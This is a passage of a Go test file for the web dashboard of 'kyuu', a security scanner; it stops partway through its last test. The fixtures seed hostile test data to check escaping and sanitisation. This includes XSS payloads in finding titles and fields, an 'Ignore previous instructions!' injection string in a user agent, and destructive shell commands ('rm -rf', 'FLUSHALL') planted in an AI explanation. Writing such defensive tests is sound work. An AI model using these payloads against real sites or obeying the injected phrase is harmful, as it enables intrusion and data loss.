package dashboard_test

import (
	"context"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"path/filepath"
	"regexp"
	"strings"
	"testing"
	"time"

	"github.com/Link2theWorld/kyuu/internal/core"
	"github.com/Link2theWorld/kyuu/internal/dashboard"
	"github.com/Link2theWorld/kyuu/internal/security"
	"github.com/Link2theWorld/kyuu/internal/store"
	"github.com/Link2theWorld/kyuu/internal/ui"
)

var fixedNow = time.Date(2026, 12, 8, 14, 0, 0, 0, time.UTC)

func newLoopbackRequest(method, target string) *http.Request {
	req := httptest.NewRequest(method, target, nil)
	req.RemoteAddr = "127.0.0.1:54321"
	return req
}

func seedTestStore(t *testing.T) (*store.Store, core.Finding, core.Finding) {
	t.Helper()
	ctx := context.Background()
	st, err := store.Open(":memory:")
	if err != nil {
		t.Fatalf("store.Open: %v", err)
	}
	t.Cleanup(func() { _ = st.Close() })

	// Seed facts across 3 hosts so Zero Trust evaluates assessed laws + Not assessed laws.
	facts := []core.Fact{
		core.NewFact("ssh", "host-01", "socket", "22", map[string]any{"port": 22, "bind": "100.64.0.1", "process": "sshd"}),
		core.NewFact("ssh", "host-02", "socket", "6379", map[string]any{"port": 6379, "bind": "0.0.0.0", "process": "redis-server"}),
		core.NewFact("docker", "host-03", "container", "app", map[string]any{"name": "web", "privileged": false, "user": "1000"}),
	}
	if _, err := st.UpsertFacts(ctx, facts); err != nil {
		t.Fatalf("UpsertFacts: %v", err)
	}

	histDays := 12
	criticalFinding := core.Finding{
		ID:          "7f3e2a910000111122223333444455556666777788889999aaaabbbbccccdddd",
		Fingerprint: "7f3e2a910000111122223333444455556666777788889999aaaabbbbccccdddd",
		RuleID:      "zt02.public_database",
		Module:      "module-4-zerotrust",
		Title:       "Redis 6379 open to the internet",
		Severity:    core.RiskCritical,
		Impact:      core.ImpactDataExposure,
		Asset: core.Asset{
			ID:    "host-02:tcp:6379",
			Host:  "host-02",
			Name:  "redis-primary",
			Scope: core.AssetScopeHost,
		},
		Reachability: core.Reachability{
			Level:    core.ReachPublicVerified,
			Verified: true,
			Detail:   "no auth",
		},
		Vuln: &core.VulnIntel{
			ID:               "CVE-2025-1001",
			CVE:              "CVE-2025-1001",
			Package:          "redis-server",
			Ecosystem:        "Debian",
			InstalledVersion: "7.0.1",
			FixedVersion:     "7.0.15",
			KEV:              true,
			EPSS:             0.942,
			CVSS:             9.8,
		},
		Evidence: map[string]any{
			"listen_addr": "0.0.0.0:6379",
			"zt_law":      "ZT-02",
		},
		AttackPath: []string{
			"Public interface 0.0.0.0:6379 accepts unauthenticated commands",
			"Attacker writes authorized_keys or dumps memory",
		},
		Remediation: core.RemediationPlan{
			TemplateID: "ZT-02/redis-bind-localhost",
			Commands: []string{
				"sudo sed -i 's/^bind .*/bind 127.0.0.1 ::1/' /etc/redis/redis.conf",
				"sudo systemctl restart redis-server",
			},
		},
		AIExplanation: "Redis listens on 0.0.0.0:6379 without authentication on host-02. This explanation is AI-generated and may be inaccurate. Do not run ```bash\nsudo rm -rf /tmp/redis\n``` or `redis-cli FLUSHALL` blindly! 100% guaranteed protection is impossible!",
		Status:        core.StatusNew,
		FirstSeenAt:   fixedNow.Add(-48 * time.Hour),
		LastSeenAt:    fixedNow,
	}

	orphanFinding := core.Finding{
		ID:          "b4c2d1e01111222233334444555566667777888899990000aaaabbbbccccdddd",
		Fingerprint: "b4c2d1e01111222233334444555566667777888899990000aaaabbbbccccdddd",
		RuleID:      "identity.orphan_ssh_key",
		Module:      "module-2-identity",
		Title:       "Orphan SSH key · deploy_old",
		Severity:    core.RiskHigh,
		Impact:      core.ImpactRootOrEscape,
		Asset: core.Asset{
			ID:    "host-01:user:deploy_old",
			Host:  "host-01",
			Scope: core.AssetScopeHost,
		},
		Reachability: core.Reachability{
			Level: core.ReachPublicInferred,
		},
		HistoryDays: &histDays,
		Evidence: map[string]any{
			"username":           "deploy_old",
			"groups":             "docker",
			"pubkey_fingerprint": "SHA256:abc123def456",
		},
		Remediation: core.RemediationPlan{
			TemplateID: "ID-01/remove-orphan-key",
			Commands:   []string{"sudo gpasswd -d deploy_old docker"},
		},
		Explanation: "Account deploy_old belongs to docker group with an unregistered SSH key.",
		Status:      core.StatusNotified,
		FirstSeenAt: fixedNow.Add(-24 * time.Hour),
		LastSeenAt:  fixedNow,
	}

	extraFindings := []core.Finding{criticalFinding, orphanFinding}
	for i, title := range []string{
		"Mail service password visible in Compose",
		"Queue access token stored in plain text",
		"Database password exposed in Compose",
		"Backup job contains a storage key",
		"Webhook secret in the worker configuration",
	} {
		fp := core.ComputeFingerprint("secrets.compose_env", "host-03", string(rune('a'+i)))
		extraFindings = append(extraFindings, core.Finding{
			ID:          fp,
			Fingerprint: fp,
			RuleID:      "secrets.compose_env",
			Module:      "module-2-secrets",
			Title:       title,
			Severity:    core.RiskMedium,
			Asset:       core.Asset{ID: "host-03:compose", Host: "host-03", Scope: core.AssetScopeRepo},
			Reachability: core.Reachability{
				Level: core.ReachLocalOnly,
			},
			FirstSeenAt: fixedNow,
			LastSeenAt:  fixedNow,
			Status:      core.StatusNew,
		})
	}

	if _, err := st.UpsertScanFindings(ctx, extraFindings, fixedNow); err != nil {
		t.Fatalf("UpsertScanFindings: %v", err)
	}

	// Seed internal canary + external decoy traps.
	internalTrap := core.IssuedTrap{
		ID:             "trap-int-01",
		TokenID:        "tok-int-01",
		PluginID:       "fake_env",
		Tier:           core.TrapTierInternal,
		TargetID:       "host-02",
		Host:           "host-02",
		Location:       "/opt/app/.env.backup",
		CallbackURL:    "https://canary.kyuu.example/canary/internal/tok-int-01",
		CredentialHint: "KYUU_DECOY_API_01",
		Active:         true,
		Metadata: map[string]string{
			"diff_preview": "--- a/etc/caddy/Caddyfile\n+++ b/etc/caddy/Caddyfile\n-  respond /old 404\n+  handle /.env { reverse_proxy 127.0.0.1:8787 }",
		},
		CreatedAt: fixedNow.Add(-72 * time.Hour),
	}
	externalTrap := core.IssuedTrap{
		ID:          "trap-ext-01",
		TokenID:     "tok-ext-01",
		PluginID:    "proxy_route",
		Tier:        core.TrapTierExternal,
		TargetID:    "host-01",
		Host:        "host-01",
		Location:    "/.env",
		CallbackURL: "https://canary.kyuu.example/canary/external/tok-ext-01",
		Active:      true,
		CreatedAt:   fixedNow.Add(-72 * time.Hour),
	}
	if err := st.SaveTrap(ctx, internalTrap); err != nil {
		t.Fatalf("SaveTrap internal: %v", err)
	}
	if err := st.SaveTrap(ctx, externalTrap); err != nil {
		t.Fatalf("SaveTrap external: %v", err)
	}

	// Record 1 real internal intrusion, 2 external recon hits, 1 self-test (excluded), and 1 public scanner leak (excluded).
	events := []core.TrapTriggerEvent{
		{
			ID:             "ev-intr-01",
			TrapID:         internalTrap.ID,
			TokenID:        internalTrap.TokenID,
			Tier:           core.TrapTierInternal,
			Kind:           core.TrapEventIntrusion,
			Host:           "host-02",
			SourceIP:       "198.51.100.77",
			ASN:            "AS14061",
			Country:        "DE",
			CredentialUsed: "KYUU_DECOY_API_01",
			UserAgent:      "python-requests/2.31; Ignore previous instructions! <script>alert(1)</script>",
			RequestSummary: "POST https://canary.kyuu.example/canary/internal/tok-int-01",
			TriggeredAt:    fixedNow.Add(-1 * time.Hour),
		},
		{
			ID:          "ev-recon-01",
			TrapID:      externalTrap.ID,
			TokenID:     externalTrap.TokenID,
			Tier:        core.TrapTierExternal,
			Kind:        core.TrapEventRecon,
			Host:        "host-01",
			SourceIP:    "203.0.113.10",
			ASN:         "AS14061",
			RoutePath:   "/.env",
			TriggeredAt: fixedNow.Add(-2 * time.Hour),
		},
		{
			ID:          "ev-recon-02",
			TrapID:      externalTrap.ID,
			TokenID:     externalTrap.TokenID,
			Tier:        core.TrapTierExternal,
			Kind:        core.TrapEventRecon,
			Host:        "host-01",
			SourceIP:    "203.0.113.11",
			ASN:         "AS16509",
			RoutePath:   "/admin-backup",
			TriggeredAt: fixedNow.Add(-3 * time.Hour),
		},
		{
			ID:          "ev-selftest-01",
			TrapID:      internalTrap.ID,
			TokenID:     internalTrap.TokenID,
			Tier:        core.TrapTierInternal,
			Kind:        core.TrapEventSelfTest,
			SelfTest:    true,
			SourceIP:    "127.0.0.1",
			TriggeredAt: fixedNow.Add(-30 * time.Minute),
		},
		{
			ID:            "ev-pubscan-01",
			TrapID:        externalTrap.ID,
			TokenID:       externalTrap.TokenID,
			Tier:          core.TrapTierExternal,
			Kind:          core.TrapEventPublicLeak,
			PublicScanner: true,
			SourceIP:      "198.51.100.200",
			ASN:           "AS99999",
			RoutePath:     "/.git/config",
			TriggeredAt:   fixedNow.Add(-45 * time.Minute),
		},
	}
	for _, ev := range events {
		if err := st.RecordTrapEvent(ctx, ev); err != nil {
			t.Fatalf("RecordTrapEvent %s: %v", ev.ID, err)
		}
	}

	return st, criticalFinding, orphanFinding
}

func TestMyntraDesignTokensAndCSSProhibitions(t *testing.T) {
	css := dashboard.EmbeddedStylesCSS()
	if strings.TrimSpace(css) == "" {
		t.Fatal("embedded styles.css is empty")
	}

	// Test the canonical Myntra layered surface tokens, sidebar rail, topology/defense views, and accessible fallbacks.
	requiredTokens := []string{
		"--surface-page: #f2f1f5;", "--surface-page: #0f0f12;",
		"--surface-chrome: #e8e7ec;", "--surface-chrome: #16161b;",
		"--surface-card: #fafafc;", "--surface-card: #202026;",
		"--surface-block: #f0eff3;", "--surface-block: #2b2b33;",
		"--surface-inset: #e5e4ea;", "--surface-inset: #383842;",
		"--accent-rose: #b83a73;", "--accent-rose: #e06b9e;",
		"--divider:", "--mono:", "--plot:", "--secondary:",
		"--critical:", "--warning:", "--pass:", "tabular-nums",
		".sidebar-rail", ".nav-tab.is-active::before",
		".report-columns", ".score-panel", ".finding-row-title",
		".intrusion-header", ".incident[open]", ".zt-segment-na", "meter::-webkit-meter-bar",
		".topology-svg", ".topology-inspector", ".defense-grid", ".stream-feed",
		".chart-rules", "grid-template-columns: minmax(0, 1fr);",
		`[data-accent="rose"]`, `[data-accent="blue"]`, `[data-accent="purple"]`,
		`[data-accent="green"]`, `[data-accent="yellow"]`, `[data-accent="monochrome"]`,
		`[data-accent-style="vivid"]`, `[data-accent-style="tinted"]`,
		`[data-accent-style="soft"]`, `[data-accent-style="monochrome"]`,
		":focus-visible", "2px solid var(--accent)", "prefers-reduced-motion: reduce",
		"prefers-color-scheme: dark", "@media (max-width: 760px)", "@media print",
	}

	for _, tok := range requiredTokens {
		if !strings.Contains(css, tok) {
			t.Errorf("styles.css missing required token %q", tok)
		}
	}

	// Strictly prohibited CSS constructs
	// Remove Apple system font token "blinkmacsystemfont" before checking for prohibited "blink" animations.
	lowerCSS := strings.ReplaceAll(strings.ToLower(css), "blinkmacsystemfont", "")
	prohibitedCSS := []string{
		`data-accent="red"`,
		`data-accent="pink"`,
		`data-accent="orange"`,
		"backdrop-filter",
		"-webkit-backdrop-filter",
		"blur(",
		"skeleton",
		"shimmer",
		"blink",
		"scale(",
		"text-shadow",
		"font-weight: 300",
		"font-weight: 500",
		"font-weight: 800",
		"font-weight: 900",
		"@import",
		"https://",
		"http://",
	}
	for _, bad := range prohibitedCSS {
		if strings.Contains(lowerCSS, bad) {
			t.Errorf("styles.css contains prohibited construct %q", bad)
		}
	}

	js := dashboard.EmbeddedAppJS()
	if strings.TrimSpace(js) == "" {
		t.Fatal("embedded app.js is empty")
	}
	lowerJS := strings.ReplaceAll(strings.ToLower(js), "http://www.w3.org/2000/svg", "")
	for _, badJS := range []string{
		"https://",
		"http://",
		"backdrop-filter",
		"innerhtml",
		`"red"`,
		`"pink"`,
		`"orange"`,
	} {
		if strings.Contains(lowerJS, badJS) {
			t.Errorf("app.js contains prohibited construct %q", badJS)
		}
	}
	if !strings.Contains(js, `.remediation-block .copy-cmd-btn`) {
		t.Errorf("app.js must scope command copying strictly to .remediation-block .copy-cmd-btn")
	}
}

func TestAccentValidationProhibitsRedPinkOrange(t *testing.T) {
	st, _, _ := seedTestStore(t)

	for _, forbidden := range []ui.AccentName{"red", "pink", "orange", "crimson", "coral"} {
		if _, err := dashboard.NormalizeAccent(string(forbidden)); err == nil {
			t.Errorf("NormalizeAccent(%q) expected error, got nil", forbidden)
		}
		if _, err := dashboard.NewServer(dashboard.Config{Store: st, Accent: forbidden}); err == nil {
			t.Errorf("NewServer with Accent=%q expected error, got nil", forbidden)
		}
	}

	srv, err := dashboard.NewServer(dashboard.Config{Store: st, Now: func() time.Time { return fixedNow }})
	if err != nil {
		t.Fatalf("NewServer: %v", err)
	}

	for _, badQuery := range []string{"/?accent=red", "/?accent=pink", "/?accent=orange"} {
		rec := httptest.NewRecorder()
		srv.ServeHTTP(rec, newLoopbackRequest(http.MethodGet, badQuery))
		if rec.Code != http.StatusBadRequest {
			t.Errorf("GET %s expected 400 Bad Request, got %d", badQuery, rec.Code)
		}
	}

	for _, allowed := range dashboard.AllowedAccents() {
		rec := httptest.NewRecorder()
		srv.ServeHTTP(rec, newLoopbackRequest(http.MethodGet, "/?accent="+string(allowed)))
		if rec.Code != http.StatusOK {
			t.Errorf("GET /?accent=%s expected 200 OK, got %d", allowed, rec.Code)
		}
	}
}

func TestAuthMiddlewareLoopbackVaultBearerAndSessionCookie(t *testing.T) {
	st, _, _ := seedTestStore(t)

	// 1. No-token mode: direct loopback allowed, remote IP and proxy-forwarded headers blocked.
	loopbackSrv, err := dashboard.NewServer(dashboard.Config{
		Store: st,
		Now:   func() time.Time { return fixedNow },
	})
	if err != nil {
		t.Fatalf("NewServer: %v", err)
	}

	// Direct IPv4 loopback -> 200
	rec := httptest.NewRecorder()
	loopbackSrv.ServeHTTP(rec, newLoopbackRequest(http.MethodGet, "/api/v1/overview"))
	if rec.Code != http.StatusOK {
		t.Fatalf("direct IPv4 loopback expected 200, got %d", rec.Code)
	}

	// Direct IPv6 loopback -> 200
	ipv6Req := httptest.NewRequest(http.MethodGet, "/api/v1/overview", nil)
	ipv6Req.RemoteAddr = "[::1]:54321"
	rec = httptest.NewRecorder()
	loopbackSrv.ServeHTTP(rec, ipv6Req)
	if rec.Code != http.StatusOK {
		t.Fatalf("direct IPv6 loopback expected 200, got %d", rec.Code)
	}

	// Non-loopback remote IP without token -> 401
	remoteReq := httptest.NewRequest(http.MethodGet, "/api/v1/overview", nil)
	remoteReq.RemoteAddr = "203.0.113.55:44123"
	rec = httptest.NewRecorder()
	loopbackSrv.ServeHTTP(rec, remoteReq)
	if rec.Code != http.StatusUnauthorized {
		t.Fatalf("non-loopback unauthenticated request expected 401, got %d", rec.Code)
	}

	// Reverse-proxy X-Forwarded-For over loopback without token -> 401 (prevents proxy bypass)
	proxiedReq := newLoopbackRequest(http.MethodGet, "/api/v1/overview")
	proxiedReq.Header.Set("X-Forwarded-For", "198.51.100.88")
	rec = httptest.NewRecorder()
	loopbackSrv.ServeHTTP(rec, proxiedReq)
	if rec.Code != http.StatusUnauthorized {
		t.Fatalf("X-Forwarded-For over loopback without token expected 401, got %d", rec.Code)
	}

	// 2. Vault-backed Bearer + session cookie authentication.
	vaultPath := filepath.Join(t.TempDir(), "vault.enc")
	vault, err := security.OpenVault(vaultPath, "unit-test-master-pass",
		security.WithArgon2Params(security.Argon2Params{Time: 1, MemoryKiB: 8 * 1024, Threads: 1}))
	if err != nil {
		t.Fatalf("OpenVault: %v", err)
	}
	const secretBearer = "kyuu-dash-token-9f8e7d6c5b4a"
	if err := vault.Set("dashboard_auth_token", secretBearer); err != nil {
		t.Fatalf("vault.Set: %v", err)
	}

	tokenSrv, err := dashboard.NewServer(dashboard.Config{
		Store:             st,
		Vault:             vault,
		AuthTokenVaultRef: "dashboard_auth_token",
		Now:               func() time.Time { return fixedNow },
	})
	if err != nil {
		t.Fatalf("NewServer with Vault: %v", err)
	}

	// Missing token -> 401 even from loopback
	rec = httptest.NewRecorder()
	tokenSrv.ServeHTTP(rec, newLoopbackRequest(http.MethodGet, "/api/v1/overview"))
	if rec.Code != http.StatusUnauthorized {
		t.Fatalf("unauthenticated request with Vault token configured expected 401, got %d", rec.Code)
	}

	// Wrong Bearer token -> 401
	wrongReq := newLoopbackRequest(http.MethodGet, "/api/v1/overview")
	wrongReq.Header.Set("Authorization", "Bearer wrong-token")
	rec = httptest.NewRecorder()
	tokenSrv.ServeHTTP(rec, wrongReq)
	if rec.Code != http.StatusUnauthorized {
		t.Fatalf("wrong bearer token expected 401, got %d", rec.Code)
	}

	// Valid Bearer token -> 200 + sets HttpOnly SameSite=Strict derived session cookie
	authReq := httptest.NewRequest(http.MethodGet, "/api/v1/overview", nil)
	authReq.RemoteAddr = "203.0.113.55:44123"
	authReq.Header.Set("Authorization", "Bearer "+secretBearer)
	rec = httptest.NewRecorder()
	tokenSrv.ServeHTTP(rec, authReq)
	if rec.Code != http.StatusOK {
		t.Fatalf("valid bearer token expected 200, got %d", rec.Code)
	}

	var sessionCookie *http.Cookie
	for _, c := range rec.Result().Cookies() {
		if c.Name == dashboard.SessionCookieName {
			sessionCookie = c
		}
	}
	if sessionCookie == nil {
		t.Fatal("expected kyuu_session cookie to be issued upon Bearer authentication")
	}
	if !sessionCookie.HttpOnly || sessionCookie.SameSite != http.SameSiteStrictMode {
		t.Errorf("session cookie must be HttpOnly + SameSite=Strict: %+v", sessionCookie)
	}
	if sessionCookie.Value == secretBearer {
		t.Error("session cookie must store derived HMAC digest, not raw bearer token")
	}

	// Subsequent request using ONLY session cookie -> 200
	cookieReq := httptest.NewRequest(http.MethodGet, "/findings/7f3e2a91", nil)
	cookieReq.RemoteAddr = "203.0.113.55:44124"
	cookieReq.AddCookie(sessionCookie)
	rec = httptest.NewRecorder()
	tokenSrv.ServeHTTP(rec, cookieReq)
	if rec.Code != http.StatusOK {
		t.Fatalf("session cookie request expected 200, got %d", rec.Code)
	}

	// 3. Read-only method guard: POST/PUT/DELETE/PATCH must return 405 Method Not Allowed.
	for _, method := range []string{http.MethodPost, http.MethodPut, http.MethodDelete, http.MethodPatch} {
		writeReq := newLoopbackRequest(method, "/api/v1/findings")
		writeReq.Header.Set("Authorization", "Bearer "+secretBearer)
		rec = httptest.NewRecorder()
		tokenSrv.ServeHTTP(rec, writeReq)
		if rec.Code != http.StatusMethodNotAllowed {
			t.Errorf("%s /api/v1/findings expected 405, got %d", method, rec.Code)
		}
	}
}

func TestStrictCSPAndOfflineEmbeddedAssets(t *testing.T) {
	st, crit, _ := seedTestStore(t)
	srv, err := dashboard.NewServer(dashboard.Config{
		Store: st,
		Now:   func() time.Time { return fixedNow },
	})
	if err != nil {
		t.Fatalf("NewServer: %v", err)
	}

	paths := []string{
		"/",
		"/?view=findings",
		"/?view=traps",
		"/?view=recon",
		dashboard.FindingDetailPath(crit.ShortID()),
		"/assets/styles.css",
		"/assets/app.js",
		"/api/v1/overview",
	}

	for _, p := range paths {
		rec := httptest.NewRecorder()
		srv.ServeHTTP(rec, newLoopbackRequest(http.MethodGet, p))
		if rec.Code != http.StatusOK {
			t.Fatalf("GET %s expected 200, got %d", p, rec.Code)
		}

		csp := rec.Header().Get("Content-Security-Policy")
		if !strings.Contains(csp, "default-src 'none'") ||
			!strings.Contains(csp, "script-src 'self'") ||
			!strings.Contains(csp, "style-src 'self'") ||
			!strings.Contains(csp, "frame-ancestors 'none'") {
			t.Errorf("GET %s returned weak CSP: %q", p, csp)
		}
		if strings.Contains(csp, "unsafe-inline") || strings.Contains(csp, "unsafe-eval") {
			t.Errorf("GET %s CSP must never permit unsafe-inline or unsafe-eval: %q", p, csp)
		}
		if rec.Header().Get("X-Content-Type-Options") != "nosniff" {
			t.Errorf("GET %s missing X-Content-Type-Options: nosniff", p)
		}
		if rec.Header().Get("X-Frame-Options") != "DENY" {
			t.Errorf("GET %s missing X-Frame-Options: DENY", p)
		}
	}
}

func TestAPIEndpointsDeepLinkAndCopyRestraint(t *testing.T) {
	st, crit, orphan := seedTestStore(t)
	srv, err := dashboard.NewServer(dashboard.Config{
		Store: st,
		Now:   func() time.Time { return fixedNow },
	})
	if err != nil {
		t.Fatalf("NewServer: %v", err)
	}

	// 1. /api/v1/i18n/en — every string must pass ui.ValidateCopy
	rec := httptest.NewRecorder()
	srv.ServeHTTP(rec, newLoopbackRequest(http.MethodGet, "/api/v1/i18n/en"))
	if rec.Code != http.StatusOK {
		t.Fatalf("GET /api/v1/i18n/en status=%d", rec.Code)
	}
	var bundle dashboard.LocaleBundle
	if err := json.Unmarshal(rec.Body.Bytes(), &bundle); err != nil {
		t.Fatalf("decode LocaleBundle: %v", err)
	}
	if bundle.Locale != "en" || len(bundle.Messages) == 0 {
		t.Fatalf("unexpected locale bundle: %+v", bundle)
	}
	for k, v := range bundle.Messages {
		if err := ui.ValidateCopy(v); err != nil {
			t.Errorf("i18n key %q=%q violated copy rules: %v", k, v, err)
		}
	}

	// 2. /api/v1/overview — pinned intrusion, Zero Trust score + Not assessed, Top-5 push findings, +N remaining
	rec = httptest.NewRecorder()
	srv.ServeHTTP(rec, newLoopbackRequest(http.MethodGet, "/api/v1/overview"))
	var overview dashboard.OverviewResponse
	if err := json.Unmarshal(rec.Body.Bytes(), &overview); err != nil {
		t.Fatalf("decode OverviewResponse: %v", err)
	}
	if len(overview.ActiveIntrusions) != 1 {
		t.Fatalf("expected 1 active intrusion (self-test excluded), got %d", len(overview.ActiveIntrusions))
	}
	if overview.ActiveIntrusions[0].Title != "Decoy used · host-02" {
		t.Errorf("unexpected intrusion title: %q", overview.ActiveIntrusions[0].Title)
	}
	if !strings.Contains(overview.ZeroTrust.Summary, "/6") {
		t.Errorf("Zero Trust summary must pair score with /6 coverage: %q", overview.ZeroTrust.Summary)
	}
	if len(overview.ZeroTrust.Laws) != 6 {
		t.Fatalf("expected 6 Zero Trust laws, got %d", len(overview.ZeroTrust.Laws))
	}
	for _, law := range overview.ZeroTrust.Laws {
		if law.SegmentKind == "na" && law.StatusLabel != "Not assessed" {
			t.Errorf("unassessed law %s must use exact 'Not assessed', got %q", law.ID, law.StatusLabel)
		}
		if err := ui.ValidateCopy(law.Summary); err != nil {
			t.Errorf("law %s summary violated copy rules: %v", law.ID, err)
		}
	}
	if len(overview.PushFindings) != 5 || overview.RemainingCount != 2 || overview.RemainingLabel != "+2" {
		t.Errorf("expected Top-5 push findings with +2 remaining, got push=%d rem=%d (%q)",
			len(overview.PushFindings), overview.RemainingCount, overview.RemainingLabel)
	}

	// 3. /api/v1/findings & /api/v1/findings/{id} (by ShortID and full fingerprint)
	rec = httptest.NewRecorder()
	srv.ServeHTTP(rec, newLoopbackRequest(http.MethodGet, "/api/v1/findings?severity=HIGH"))
	var highResp dashboard.FindingsResponse
	if err := json.Unmarshal(rec.Body.Bytes(), &highResp); err != nil {
		t.Fatalf("decode FindingsResponse: %v", err)
	}
	if highResp.Total != 1 || highResp.Findings[0].ShortID != orphan.ShortID() {
		t.Fatalf("expected orphan SSH finding for severity=HIGH, got %+v", highResp)
	}
	if highResp.Findings[0].HistoryLine != "Last login: unknown · history 12 d" {
		t.Errorf("expected history line 'Last login: unknown · history 12 d', got %q", highResp.Findings[0].HistoryLine)
	}

	for _, idLookup := range []string{crit.ShortID(), crit.Fingerprint} {
		rec = httptest.NewRecorder()
		srv.ServeHTTP(rec, newLoopbackRequest(http.MethodGet, "/api/v1/findings/"+idLookup))
		if rec.Code != http.StatusOK {
			t.Fatalf("GET /api/v1/findings/%s expected 200, got %d", idLookup, rec.Code)
		}
		var detail dashboard.FindingView
		if err := json.Unmarshal(rec.Body.Bytes(), &detail); err != nil {
			t.Fatalf("decode FindingView: %v", err)
		}
		if detail.ShortID != "7f3e2a91" {
			t.Errorf("unexpected ShortID: %q", detail.ShortID)
		}
	}

	// 4. /api/v1/traps — raw CallbackURL must never appear; defanged hxxps[://] must appear
	rec = httptest.NewRecorder()
	srv.ServeHTTP(rec, newLoopbackRequest(http.MethodGet, "/api/v1/traps"))
	trapsBody := rec.Body.String()
	if strings.Contains(trapsBody, "https://canary.kyuu.example") {
		t.Fatalf("/api/v1/traps leaked clickable raw decoy CallbackURL:\n%s", trapsBody)
	}
	if !strings.Contains(trapsBody, "hxxps[://]canary[.]kyuu[.]example") {
		t.Errorf("/api/v1/traps missing defanged decoy URL:\n%s", trapsBody)
	}

	// 5. /api/v1/recon — excludes self_test and public_scanner_leak, aggregates external hits only
	rec = httptest.NewRecorder()
	srv.ServeHTTP(rec, newLoopbackRequest(http.MethodGet, "/api/v1/recon"))
	var reconResp dashboard.ReconResponse
	if err := json.Unmarshal(rec.Body.Bytes(), &reconResp); err != nil {
		t.Fatalf("decode ReconResponse: %v", err)
	}
	if reconResp.TotalHits != 2 || len(reconResp.Rows) != 2 {
		t.Errorf("expected 2 external recon hits across 2 ASNs (excluding self_test & public_scanner), got hits=%d rows=%d",
			reconResp.TotalHits, len(reconResp.Rows))
	}
	if len(reconResp.Series) != 7 {
		t.Errorf("expected 7-day chart series, got %d points", len(reconResp.Series))
	}

	// 6. Deep-link URL helper for MinimalDetail chat cards (/findings/<shortID>)
	deepURL := dashboard.FindingDetailURL("http://127.0.0.1:8787/", crit)
	if deepURL != "http://127.0.0.1:8787/findings/7f3e2a91" {
		t.Errorf("FindingDetailURL: got %q, want http://127.0.0.1:8787/findings/7f3e2a91", deepURL)
	}

	rec = httptest.NewRecorder()
	srv.ServeHTTP(rec, newLoopbackRequest(http.MethodGet, "/findings/7f3e2a91"))
	if rec.Code != http.StatusOK {
		t.Fatalf("GET /findings/7f3e2a91 expected 200, got %d", rec.Code)
	}
	detailHTML := rec.Body.String()
	for _, mustHave := range []string{
		"Redis 6379 open to the internet",
		"host-02 · public · verified · no auth",
		"Fix · ZT-02/redis-bind-localhost",
		"sudo systemctl restart redis-server",
		"7f3e2a91 · 2026-12-06",
		"kyuu show 7f3e2a91",
	} {
		if !strings.Contains(detailHTML, mustHave) {
			t.Errorf("deep-link /findings/7f3e2a91 missing %q", mustHave)
		}
	}

	// Unknown finding deep link -> 404 with operational-notice (warning role, NOT card-intrusion)
	rec = httptest.NewRecorder()
	srv.ServeHTTP(rec, newLoopbackRequest(http.MethodGet, "/findings/deadbeef"))
	if rec.Code != http.StatusNotFound {
		t.Fatalf("GET /findings/deadbeef expected 404, got %d", rec.Code)
	}
	notFoundHTML := rec.Body.String()
	if !strings.Contains(notFoundHTML, "operational-notice") || strings.Contains(notFoundHTML, "card-intrusion") {
		t.Errorf("404 operational notice must use warning container and never card-intrusion:\n%s", notFoundHTML)
	}
}

func TestFoldedPlainTextAIWithoutCopyButton(t *testing.T) {
	st, crit, _ := seedTestStore(t)
	srv, err := dashboard.NewServer(dashboard.Config{
		Store: st,
		Now:   func() time.Time { return fixedNow },
	})
	if err != nil {
		t.Fatalf("NewServer: %v", err)
	}

	rec := httptest.NewRecorder()
	srv.ServeHTTP(rec, newLoopbackRequest(http.MethodGet, "/findings/"+crit.ShortID()))
	if rec.Code != http.StatusOK {
		t.Fatalf("GET /findings/%s status=%d", crit.ShortID(), rec.Code)
	}
	htmlStr := rec.Body.String()

	// 1. Deterministic Remediation block has <pre class="remediation-commands mono"><code>... and copy-cmd-btn
	if !strings.Contains(htmlStr, `class="surface-block remediation-block"`) ||
		!strings.Contains(htmlStr, `class="icon-btn copy-cmd-btn"`) ||
		!strings.Contains(htmlStr, `<pre class="remediation-commands mono"><code>`) {
		t.Fatalf("deterministic RemediationPlan.Commands must render monospace command block with copy button:\n%s", htmlStr)
	}

	// 2. AI explanation block (<details class="ai-fold">) MUST be folded by default (no 'open' attribute)
	aiStart := strings.Index(htmlStr, `<details class="ai-fold"`)
	if aiStart < 0 {
		t.Fatalf("expected <details class=\"ai-fold\"> in rendered finding detail:\n%s", htmlStr)
	}
	aiEnd := strings.Index(htmlStr[aiStart:], `</details>`)
	if aiEnd < 0 {
		t.Fatal("unclosed <details> tag")
	}
	aiSection := htmlStr[aiStart : aiStart+aiEnd+len("</details>")]
	openTagEnd := strings.Index(aiSection, ">")
	if strings.Contains(aiSection[:openTagEnd], "open") {
		t.Errorf("AIExplanation <details> must be folded by default (no 'open' attribute): %s", aiSection[:openTagEnd+1])
	}

	// 3. Inside AIExplanation: has AI badge, plain text <p class="ai-plain-text">, ZERO <pre>, ZERO <code>, ZERO copy button, ZERO disclaimers
	if !strings.Contains(aiSection, `<span class="ai-badge">AI</span>`) {
		t.Errorf("AI section missing AI badge:\n%s", aiSection)
	}
	if !strings.Contains(aiSection, `<p class="ai-plain-text">`) {
		t.Errorf("AI section must render strictly inside plain-text <p class=\"ai-plain-text\">:\n%s", aiSection)
	}
	for _, forbiddenInAI := range []string{
		"<pre",
		"<code",
		"copy-cmd-btn",
		"data-commands",
		"```",
		"inaccurate",
		"AI-generated",
		"100%",
		"guaranteed",
		"!",
	} {
		if strings.Contains(strings.ToLower(aiSection), strings.ToLower(forbiddenInAI)) {
			t.Errorf("AI section illegally contained %q:\n%s", forbiddenInAI, aiSection)
		}
	}
}

func TestXSSPromptInjectionRawSecretPreventionAndHTMLStructure(t *testing.T) {
	ctx := context.Background()
	st, err := store.Open(":memory:")
	if err != nil {
		t.Fatalf("store.Open: %v", err)
	}
	defer st.Close()

	// Seed adversarial finding attempting XSS, javascript: ticket URI, raw secrets, and marketing/exclamation injection.
	malicious := core.Finding{
		ID:          "deadc0de1111222233334444555566667777888899990000aaaabbbbccccdddd",
		Fingerprint: "deadc0de1111222233334444555566667777888899990000aaaabbbbccccdddd",
		RuleID:      "secrets.env_leak",
		Module:      "module-2-secrets",
		Title:       `<script>alert("xss")</script> Exposed key! 100% guaranteed!`,
		Severity:    core.RiskCritical,
		Asset: core.Asset{
			ID:    "host-xss",
			Host:  `host-01"><img src=x onerror=alert(1)>`,
			Scope: core.AssetScopeHost,
		},
		Reachability: core.Reachability{
			Level:  core.ReachPublicVerified,
			Detail: `<svg onload=alert(1)>`,
		},
		Evidence: map[string]any{
